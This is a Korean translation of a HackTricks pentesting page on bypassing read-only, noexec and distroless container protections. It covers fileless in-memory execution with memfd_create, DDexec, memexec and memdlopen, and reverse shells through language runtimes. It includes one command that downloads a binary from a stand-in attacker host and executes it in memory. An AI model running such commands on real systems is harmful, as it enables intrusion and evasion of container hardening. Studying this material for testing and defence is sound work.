# <span class="translation-source-anchor" id="bypass-fs-protections-read-only--no-exec--distroless"></span>FS 보호 우회: 읽기 전용 / 실행 금지 / Distroless

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="videos"></span>동영상

다음 동영상에서 이 페이지에 언급된 기법을 더 자세히 설명하는 내용을 확인할 수 있습니다.<sup>[[1]](#references)[[2]](#references)</sup>

- [**DEF CON 31 - 은밀성과 회피를 위한 Linux 메모리 조작 살펴보기**](https://www.youtube.com/watch?v=poHirez8jk4).<sup>[[1]](#references)</sup>
- [**DDexec-ng 및 메모리 내 dlopen()을 활용한 은밀한 침입 - HackTricks Track 2023**](https://www.youtube.com/watch?v=VM_gjjiARaU).<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="read-only--no-exec-scenario"></span>읽기 전용 / 실행 금지 시나리오

컨테이너에서 보안 컨텍스트에 **`readOnlyRootFilesystem: true`** 를 설정하면 루트 파일 시스템을 읽기 전용으로 마운트할 수 있습니다.<sup>[[3]](#references)</sup> 예:

<pre class="language-yaml"><code class="lang-yaml">apiVersion: v1
kind: Pod
metadata:
  name: alpine-pod
spec:
  containers:
  - name: alpine
    image: alpine
    securityContext:
<strong>      readOnlyRootFilesystem: true
</strong>    command: ["sh", "-c", "while true; do sleep 1000; done"]
</code></pre>

루트 파일 시스템을 읽기 전용으로 설정해도 별도로 마운트된 볼륨까지 읽기 전용이 되는 것은 아닙니다. Docker는 **`/dev/shm`** 을 IPC 마운트로 취급하며, `rw` 및 `noexec`와 같은 tmpfs 옵션은 런타임 구성에 따라 달라집니다. 어느 쪽 동작도 당연하다고 여기지 말고 대상 컨테이너의 마운트 옵션을 확인하세요.<sup>[[4]](#references)[[5]](#references)</sup>

> [!WARNING]
> 레드팀 관점에서는 이러한 조합 때문에 이미 사용할 수 있는 것이 아닌 바이너리(예: 백도어나 열거 도구)를 다운로드하고 실행하기 어려워질 수 있습니다.<sup>[[4]](#references)[[5]](#references)</sup>

## <span class="translation-source-anchor" id="easiest-bypass-scripts"></span>가장 쉬운 우회 방법: 스크립트

`noexec` 마운트는 해당 마운트에 있는 바이너리를 직접 실행하지 못하게 하지만, 인터프리터는 여전히 스크립트를 읽고 해석할 수 있습니다. 따라서 `sh` 또는 `python`이 있으면 해당 인터프리터를 통해 셸 스크립트나 Python 스크립트를 실행할 수 있습니다.<sup>[[5]](#references)</sup>

필요한 도구 자체가 바이너리인 경우에는 이 방법이 도움이 되지 않습니다.<sup>[[5]](#references)</sup>

## <span class="translation-source-anchor" id="memory-bypasses"></span>메모리 기반 우회 방법

마운트된 경로에서 직접 실행하는 것이 차단된 경우, ELF를 메모리에 로드한 뒤 메모리 내 경로를 통해 실행하는 방법이 있습니다. 이렇게 하면 해당 마운트의 `noexec` 검사를 우회할 수 있지만, 다른 커널 제어, 권한 또는 정책까지 없애지는 않습니다.<sup>[[5]](#references)[[6]](#references)</sup>

### <span class="translation-source-anchor" id="fd--exec-syscall-bypass"></span>FD 및 exec 시스템 호출 우회

스크립팅 런타임에서 관련 Linux 인터페이스에 접근할 수 있다면, **`memfd_create(2)`** 를 사용해 익명 메모리 기반 파일 디스크립터를 만들고 ELF 바이트를 기록한 다음, FD 기반 실행 경로를 사용할 수 있습니다. [**fileless-elf-exec**](https://github.com/nnsee/fileless-elf-exec) 프로젝트는 이 작업 흐름을 위한 압축 및 base64 인코딩된 Python, Perl 또는 Ruby 코드를 생성합니다.<sup>[[6]](#references)[[7]](#references)</sup>

현재 이 프로젝트 문서에는 Python, Perl, Ruby 대상이 나와 있습니다. PHP나 Node에는 런타임별로 다른 기법이나 확장이 필요하므로, 특정 언어용 생성기가 없다고 해서 메모리 내 실행이 불가능한 것은 아닙니다.<sup>[[6]](#references)[[12]](#references)</sup>

익명 파일 실행, 관련 스테이징 패턴, 탐지 및 포렌식 수집에 관한 더 폭넓은 설명은 [Linux 파일리스 실행](../../../post-exploitation/linux-fileless-execution.md)을 참조하세요.

> [!WARNING]
> 일반 실행 파일을 **`/dev/shm`** 에 기록해도 해당 마운트의 **`noexec`** 설정이 적용됩니다. 일반 파일 디스크립터로 파일을 여는 것만으로는 마운트 정책이 바뀌지 않습니다.<sup>[[5]](#references)</sup>
>
> 정확히 어떤 메모리 실행 방식을 사용할지는 런타임, 아키텍처, 커널 및 사용 가능한 권한에 따라서도 달라집니다.<sup>[[6]](#references)[[7]](#references)[[12]](#references)</sup>

### DDexec / EverythingExec

[**DDexec / EverythingExec**](https://github.com/arget13/DDexec)는 실행 중인 셸 프로세스의 **`/proc/self/mem`** 에 스테이저와 로더를 기록한 다음, 해당 코드로 제어를 넘깁니다.<sup>[[8]](#references)</sup>

이렇게 하면 제공된 바이너리를 실행 가능한 파일 시스템에 먼저 배치하지 않고도 프로세스가 해당 바이너리를 로드할 수 있습니다.<sup>[[8]](#references)</sup>

> [!TIP]
> **DDexec / EverythingExec**는 셸코드나 바이너리를 **메모리**에서 로드하고 **실행**할 수 있습니다.<sup>[[8]](#references)</sup>

```bash
# Basic example
wget -O- https://attacker.com/binary.elf | base64 -w0 | bash ddexec.sh argv0 foo bar
```

이 기법에 관한 자세한 내용은 GitHub 또는 다음 자료를 확인하세요:

{{#ref}}
ddexec.md
{{#endref}}

### MemExec

[**Memexec**](https://github.com/arget13/memexec)는 데몬으로 실행되는 DDexec 구현체입니다. 데몬은 인수와 원시 프로그램 바이트가 포함된 요청을 수신하고, 각 프로그램을 로드하고 실행할 자식 프로세스를 생성하며, 부모 프로세스는 서버로 유지합니다.<sup>[[9]](#references)</sup>

저장소에는 [a.php](https://github.com/arget13/memexec/blob/main/a.php)에서 **PHP 리버스 셸을 사용해 바이너리를 실행하는 memexec 예제**가 포함되어 있습니다.<sup>[[9]](#references)</sup>

### Memdlopen

DDexec와 비슷한 목적을 가진 [**memdlopen**](https://github.com/arget13/memdlopen)은 공유 객체나 프로그램을 위한 파일리스 `dlopen()` 구현체입니다. README에는 현재 ARM64 지원이 문서화되어 있으므로 사용 전에 대상 아키텍처를 확인하세요.<sup>[[10]](#references)</sup>

## <span class="translation-source-anchor" id="distroless-bypass"></span>Distroless 우회

**distroless가 실제로 무엇인지**, 어떤 경우에 유용하거나 그렇지 않은지, 그리고 컨테이너에서 침해 후 공격 기법을 어떻게 바꾸는지 자세히 설명한 내용은 다음을 확인하세요:

{{#ref}}
../../../containers-namespaces/container-security/distroless.md
{{#endref}}

### <span class="translation-source-anchor" id="what-is-distroless"></span>Distroless란 무엇인가

Distroless 이미지에는 애플리케이션과 런타임 종속 항목만 포함됩니다. 공식 이미지는 패키지 관리자, 셸, 그리고 표준 Linux 배포판에 포함될 것으로 예상되는 기타 프로그램을 제외합니다.<sup>[[11]](#references)</sup>

런타임 이미지를 이러한 종속 항목만으로 구성하면 프로덕션 환경에 설치되는 소프트웨어와 검사 및 추적해야 하는 항목의 양이 줄어듭니다.<sup>[[11]](#references)</sup>

### <span class="translation-source-anchor" id="reverse-shell"></span>리버스 셸

Distroless 컨테이너에서는 일반 셸을 위한 **`sh` 또는 `bash`를 찾을 수 없을 수도** 있고, `ls`, `whoami`, `id`와 같은 일반적인 유틸리티도 없을 수 있습니다.<sup>[[11]](#references)</sup>

> [!WARNING]
> 따라서 일반적인 셸 기반 리버스 셸이나 유틸리티 기반 열거가 작동하지 않을 수 있습니다.<sup>[[11]](#references)</sup>

침해된 애플리케이션에 언어 런타임(예: Flask 애플리케이션의 Python 또는 Node 애플리케이션의 Node.js)이 포함되어 있다면, RCE를 통해 해당 런타임을 사용해 명령 채널을 만들고 API로 시스템을 검사할 수 있을 수도 있습니다.<sup>[[11]](#references)[[12]](#references)</sup>

> [!TIP]
> 사용 가능한 스크립팅 언어의 기능을 활용해 **시스템을 열거**하세요.<sup>[[12]](#references)</sup>

**읽기 전용/실행 불가** 보호가 적용되지 않은 경우, 명령 채널을 통해 쓰기 가능한 실행 마운트에 바이너리를 기록하고 실행할 수 있습니다. 먼저 마운트 옵션과 권한을 확인하세요.<sup>[[4]](#references)[[5]](#references)</sup>

> [!TIP]
> 이러한 보호가 적용된 경우 런타임, 커널, 권한이 허용하는 범위에서 **위의 메모리 실행 기법**을 사용하세요.<sup>[[6]](#references)[[8]](#references)[[10]](#references)</sup>

[**DistrolessRCE**](https://github.com/carlospolop/DistrolessRCE)에서 RCE 취약점을 악용해 스크립팅 언어 기반 **리버스 셸**을 얻고 메모리에서 바이너리를 실행하는 **예제**를 확인할 수 있습니다.<sup>[[12]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [DEF CON 31 - 은밀성과 회피를 위한 Linux 메모리 조작 탐구](https://www.youtube.com/watch?v=poHirez8jk4)
- [2] [DDexec-ng를 사용한 은밀한 침입 및 메모리 내 dlopen() - HackTricks Track 2023](https://www.youtube.com/watch?v=VM_gjjiARaU)
- [3] [Pod 또는 컨테이너의 보안 컨텍스트 구성](https://kubernetes.io/docs/tasks/configure-pod-container/security-context/)
- [4] [docker container run](https://docs.docker.com/reference/cli/docker/container/run)
- [5] [mount(8) - Linux 매뉴얼 페이지](https://man7.org/linux/man-pages/man8/mount.8.html)
- [6] [fileless-elf-exec](https://github.com/nnsee/fileless-elf-exec)
- [7] [memfd_create(2) - Linux 매뉴얼 페이지](https://man7.org/linux/man-pages/man2/memfd_create.2.html)
- [8] [DDexec](https://github.com/arget13/DDexec)
- [9] [memexec](https://github.com/arget13/memexec)
- [10] [memdlopen](https://github.com/arget13/memdlopen)
- [11] [GoogleContainerTools/distroless](https://github.com/GoogleContainerTools/distroless)
- [12] [DistrolessRCE](https://github.com/carlospolop/DistrolessRCE)

{{#include ../../../../banners/hacktricks-training.md}}
